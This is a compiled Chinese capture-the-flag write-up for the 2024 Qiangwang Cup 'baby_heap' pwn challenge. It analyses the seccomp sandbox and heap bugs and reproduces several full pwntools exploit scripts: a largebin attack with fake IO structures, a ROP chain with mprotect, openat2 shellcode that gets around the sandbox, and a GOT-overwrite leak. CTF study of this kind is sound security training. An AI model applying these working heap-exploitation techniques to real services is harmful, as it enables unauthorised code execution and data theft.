---
赛事: 强网杯（第八届）
年份: 2024
阶段: 初赛（线上赛，2024-11-02 起，赛程 32 小时）
题目: baby_heap
方向: Pwn
来源: https://github.com/CTF-Archives/2024-qwbs8, https://cn-sec.com/archives/3354853.html, https://cn-sec.com/archives/3363093.html, https://blog.wm-team.cn/index.php/archives/85, https://blog.xmcve.com/2024/11/04/强网杯2024-Writeup, https://xz.aliyun.com/news/15636, https://zjw1nd.github.io/2024/11/10/How2Heap实战——强网杯2024babyheap
抓取时间: 2026-12-13
完整度: 完整
---

# baby_heap（Pwn · 强网杯 2024 初赛）

## 题面

> 官方题面仅登记题目名与附件，未提供文字描述（README 原文为 None）。

## 分析

经典菜单堆。保护全开（Full RELRO / Canary / NX / PIE / SHSTK / IBT），沙箱（seccomp）**只 kill 掉 open / execve / openat**，`execveat` 与 `openat2`/`read`/`write` 都可用。

功能特点：

- `add`：堆块必须 **> 0x500**（基本只能是 largebin 或 mmap），最多 add 6 次；
- `delete`：**没有 check**，同一地址可多次 free ⇒ 白给 UAF；
- `edit`：**只能用一次**，不检查是否已释放；
- `show`：**只能用一次**；
- 隐藏功能两个（各一次）：一个操作 env，一个可在**任意地址写 16 字节**——但只能写 libc 段及其后，且 libc 段内只能写 `_IO_2_1_stdin` 之前的地址。

环境：Ubuntu GLIBC **2.35-0ubuntu3.7**（`docker pull roderickchan/debug_pwn_env:22.04-2.35-0ubuntu3.7-20240421`）。

### 两条打法

**① W&M / xz_pwn：largebin attack 打 `_IO_list_all` + Fake IO**

题目把 `_IO_wfile_jumps` 表**删空了**（`libc+0x217000~0x217300` 被清零），所以改用 `libc+0x216F40` 处的 `_IO_wfile_overflow` / `_IO_wfile_jumps_maybe_mmap` 作 vtable。

技巧：`edit` 只有一次，所以在**同一次 edit** 里既写 `ck2` 的 `bk_nextsize` 完成 largebin attack，又把 Fake IO 布置在 `ck2` 上——attack 后 `_IO_list_all` 先指向 `ck1`，再把 `ck1` `add` 出来、出入 bin，`_IO_list_all` 最终指向 `ck2`。

泄漏：`show` 出 `libcbase - 0x21b110`；`heapbase = u64(recv(8)) - 0x1950`；`fake_IO_addr = heapbase + 0x1950`。最后走 **openat2** 绕过被 ban 的 open/openat，`read`/`write` 正常。

**② cnsec_3（作者怀疑是非预期）：GOT 链泄环境变量**

用隐藏的「任意地址写 16 字节」改 GOT：`putenv` 会触发 `__strncmp_avx2`，把它改成 `printf`，就能直接打印环境变量——动态 flag 一般都靠环境变量下发。

## 保护与沙箱

```
[*] '/local/ctf/qwbs8/baby_heap/pwn'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    SHSTK:      Enabled
    IBT:        Enabled
```



```
line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x00000004  A = arch
 0001: 0x15 0x00 0x07 0xc000003e  if (A != ARCH_X86_64) goto 0009
 0002: 0x20 0x00 0x00 0x00000000  A = sys_number
 0003: 0x35 0x00 0x01 0x40000000  if (A < 0x40000000) goto 0005
 0004: 0x15 0x00 0x04 0xffffffff  if (A != 0xffffffff) goto 0009
 0005: 0x15 0x03 0x00 0x00000002  if (A == open) goto 0009
 0006: 0x15 0x02 0x00 0x0000003b  if (A == execve) goto 0009
 0007: 0x15 0x01 0x00 0x00000101  if (A == openat) goto 0009
 0008: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0009: 0x06 0x00 0x00 0x00000000  return KILL
```


## exp（W&M / cnsec_wm 完整版）

```
from pwn import *
from LibcSearcher import *
from ctypes import *
from struct import pack
import numpy as np
import base64

        

p=remote('47.93.55.85',20637)
context(arch='amd64', os='linux', log_level='debug')

context.terminal = ['wt.exe', '-w', "0", "sp", "-d", ".", "wsl.exe", "-d", "Ubuntu-22.04", "bash", "-c"]

elf = ELF('./pwn')
libc = ELF('./libc.so.6')

def lg(buf):
    log.success(f'\033[33m{buf}:{eval(buf):#x}\033[0m')

def menu(index):
    p.recvuntil('Enter your choice:')
    p.sendline(str(index))

def add(size):
    menu(1)
    p.recvuntil('Enter your commodity size')
    p.sendline(str(size))

def show(index):
    menu(4)
    p.recvuntil('Enter which to show:')
    p.sendline(str(index))

def edit(index,content):
    menu(3)
    p.recvuntil('Enter which to edit:')
    p.sendline(str(index))
    p.recvuntil('Input the content')
    p.send(content)

def free(index):
    menu(2)
    p.recvuntil('Enter which to delete:')
    p.sendline(str(index))

add(0x510)
add(0x510)
add(0x500)

free(1)
add(0x1000)
show(1)

large = u64(p.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))
libc_base = large - 2208016
p.recv(10)
heap_base = u64(p.recv(6).ljust(8,b"\x00"))+0x28
lg('libc_base')
lg("heap_base")

target = libc_base+libc.symbols['_IO_list_all']-0x20
fake_io_read = flat({
    0x0: 0x8000 | 0x40 | 0x1000, 
    0x20: target, 
    0x28: target - 0x100, 
    0x68: target-0x100, 
    0x70: 0, 
    0xc0: 0, 
    0xd8: libc_base + libc.symbols['_IO_file_jumps'] - 0x8, 
}, filler=b'\x00')

payload = p64(large)*2+p64(target-0x100)+p64(libc_base+libc.symbols['_IO_list_all']-0x20)+fake_io_read[0x30:]
edit(1,payload)

free(3)
add(0x1000)
add(0x500)
menu(6)
p.recvuntil('Input your target addr \n')

p.sendline(b'1')

fake_io_read = flat({
    0x0: 0x8000 | 0x40 | 0x1000, 
    0x20: heap_base + 0x5000, 
    0x28: heap_base + 0x5000 + 0x500, 
    0x68: heap_base + 0x5000, 
    0x70: 0, 
    0xc0: 0, 
    0xd8: libc_base + libc.symbols['_IO_file_jumps'] - 0x8, 
}, filler=b'\x00')
p.send(fake_io_read)

fake_io_write = flat({
    0x00: 0x8000 | 0x800 | 0x1000, 
    0x20: libc_base+libc.symbols["environ"], 
    0x28: libc_base+libc.symbols["environ"] + 8, 
    0x68: heap_base + 0x5000 + 0x100, 
    0x70: 1, 
    0xc0: 0, 
    0xd8: libc_base + libc.symbols['_IO_file_jumps'], 
}, filler=b'\x00')
payload = fake_io_write.ljust(0x100, b'\x00')

fake_io_read = flat({
    0x00: 0x8000 | 0x40 | 0x1000, 
    0x20: heap_base + 0x5000 + 0x200, 
    0x28: heap_base + 0x5000 + 0x500, 
    0x68: heap_base + 0x5000 + 0x200, 
    0x70: 0, 
    0xc0: 0, 
    0xd8: libc_base + libc.symbols['_IO_file_jumps'] - 0x8, 
}, filler=b'\x00')
payload += fake_io_read.ljust(0x100, b'\x00')

sleep(0.1)
p.send(payload)

stack = u64(p.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))
lg("stack")
target = stack - 720 - 8 
lg('target')

fake_io_read = flat({
    0x00: 0x8000 | 0x40 | 0x1000, 
    0x20: target, 
    0x28: target + 0x200, 
    0x68: 0, 
    0x70: 0, 
    0xc0: 0, 
    0xd8: libc_base + libc.symbols['_IO_file_jumps'] - 0x8, 
}, filler=b'\x00')

sleep(0.1)
p.send(fake_io_read)

pop_rdi_ret = libc_base + 0x000000000002a3e5
pop_rsi_ret = libc_base + 0x000000000016333a
pop_rdx_rbx_ret = libc_base + 0x00000000000904a9
pop_rax_ret = libc_base + 0x0000000000045eb0
syscall_ret = libc_base + 0x0000000000091316
pop_rax_call_rax = libc_base + 0x0000000000166369
shellcode_addr = target + 0x60
mprotect = libc_base + libc.symbols['mprotect']
pop_rbp_ret = libc_base + 0x000000000002a2e0

shellcode = asm("""
    mov rax, 0x67616c66
    push rax
    xor rdi, rdi
    sub rdi, 100
    mov rsi, rsp
    push 0
    push 0
    push 0
    mov rdx, rsp
    mov r10, 0x18
    push SYS_openat2
    pop rax
    syscall
    mov rdi,rax
    mov rsi,rsp
    mov edx,0x100
    xor eax,eax
    syscall
    mov edi,1
    mov rsi,rsp
    push 1
    pop rax
    syscall 
""")

payload = flat([
    pop_rdi_ret, target & ~0xfff,
    pop_rsi_ret, 0x2000,
    pop_rdx_rbx_ret, 7, 0,
    mprotect, 
    pop_rbp_ret, heap_base + 0x3000,
    pop_rax_call_rax, shellcode_addr
])

payload += shellcode

sleep(0.1)
p.send(payload)

p.interactive()
```


## exp（xmcve 版，largebin attack + `_IO_wfile_jumps_maybe_mmap`）

```
from pwn import *
from struct import pack
from ctypes import *
import base64
from subprocess import run

from struct import pack
import tty

def debug(c = 0):
    if(c):
        gdb.attach(p, c)
    else:
        gdb.attach(p)
        pause()
def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))

s = lambda data : p.send(data)
sa  = lambda text,data  :p.sendafter(text, data)
sl  = lambda data   :p.sendline(data)
sla = lambda text,data  :p.sendlineafter(text, data)
r   = lambda num=4096   :p.recv(num)
rl  = lambda text   :p.recvuntil(text)
pr = lambda num=4096 :print(p.recv(num))
inter   = lambda        :p.interactive()
l32 = lambda    :u32(p.recvuntil(b'\xf7')[-4:].ljust(4,b'\x00'))
l64 = lambda    :u64(p.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))
uu32    = lambda    :u32(p.recv(4).ljust(4,b'\x00'))
uu64    = lambda    :u64(p.recv(6).ljust(8,b'\x00'))
int16   = lambda data   :int(data,16)
lg= lambda s, num   :p.success('%s -> 0x%x' % (s, num))

context(os='linux', arch='amd64', log_level='debug')

p = process('./pwn')
elf = ELF('./pwn')
libc = ELF('./libc-2.35.so')

def add(size):
  sla('choice: \n', str(1))
  sla('size \n', str(size))
def delete(idx):
  sla('choice: \n', str(2))
  sla('delete: \n', str(idx))
def edit(idx, data):
  sla('choice: \n', str(3))
  sla('edit: \n', str(idx))
  sa(b'content', data)
def show(idx):
  sla('choice: \n', str(4))
  sla('show: \n', str(idx))
def eenv(idx):
  sla('choice: \n', str(5))
  sla('sad !\n', str(idx))

eenv(2)

add(0x520) 
add(0x500) 
add(0x510) 

delete(1)
add(0x568) 
delete(3)

show(1)

rl(b'The content is here \n')
libc_base = u64(r(8)) - 0x21b110
r(8)
heap_base = u64(r(8)) - 0x1950
IO_list_all = libc_base + libc.sym['_IO_list_all']

fake_io_addr = heap_base + 0x1950
io_all = libc_base + libc.sym['_IO_list_all']  
wfile = libc_base + libc.sym['_IO_wfile_jumps']   
_IO_wfile_jumps_maybe_mmap = libc_base + 0x216f40
lock = heap_base + 0x3000

setcontext = libc_base + libc.sym['setcontext'] + 61
leave = libc_base + 0x000000000004da83
ret = libc_base + 0x00000000000467c9
rdi = libc_base + 0x000000000002a3e5
rsi = libc_base + 0x000000000002be51
rdx_r12 = libc_base + 0x000000000011f2e7
rax = libc_base + 0x0000000000045eb0
mprotect = libc_base + libc.sym['mprotect']

pl= p64(0) + p64(0) + p64(0) + p64(IO_list_all-0x20)
pl+=p64(0)*2 + p64(0) + p64(fake_io_addr+0x10)
pl+=p64(0)*4
pl+=p64(0)*3 + p64(lock)
pl+=p64(0)*2 + p64(fake_io_addr+0xe0) + p64(0)
pl+=p64(0)*4
pl+=p64(0) + p64(_IO_wfile_jumps_maybe_mmap) 
pl+=p64(setcontext)
pl+=p64(0)*(0x7 + 0x14 - 8) + p64(heap_base + 0x1b18) + p64(ret) + p64(0)*6 + p64(heap_base + 0x1a30 - 0x68)
pl += p64(rdi) + p64(heap_base >> 12 << 12) + p64(rsi) + p64(0x2000) + p64(rdx_r12) + p64(7)*2 + p64(mprotect) + p64(heap_base + 0x1b60)

pl += asm(f'mov rax, 0x67616c66; push rax; push rsp; pop rsi; mov rdi, -0x64; mov rax, 437; mov rdx, {heap_base + 0x3000}; mov r10, 0x18; syscall;')

pl += asm(shellcraft.read(3, heap_base + 0x3000, 0x100) + shellcraft.write(1, heap_base + 0x3000, 0x100))

edit(1, pl)

add(0x500) 

sla('choice: \n', str(3))

lg('IO_list_all', IO_list_all)
lg('heap_base', heap_base)  
lg('libc_base', libc_base)

while 1 : pr()
pause()
```


## 另一版片段（xz_pwn）

```
from pwnlib.util.packing import u64
from pwnlib.util.packing import u32
from pwnlib.util.packing import u16
from pwnlib.util.packing import u8
from pwnlib.util.packing import p64
from pwnlib.util.packing import p32
from pwnlib.util.packing import p16
from pwnlib.util.packing import p8
from pwn import *
from ctypes import *
context(os='linux', arch='amd64', log_level='debug')
```


关键偏移：magic_gadget `0x16A06A`、leave_ret `0x4da83`、pop_rdi `0x2a3e5`、pop_rsi `0x2be51`、pop_rdx_r12 `0x11f2e7`；`fake_IO_addr = heapbase + 0x1950`。


## 作者的非预期打法（GOT → printf）

见 cnsec_3 原文的 exp 片段（`oooo(p64(libc_got_strlen), p64(libc.sym["printf"]))`），改完 GOT 后调 `secret()` 直接打印环境变量。

## flag

`flag{648fed8f-4c88-4f72-a855-ad444999afbc}`（cn-sec 转载的 exp 输出给出）。
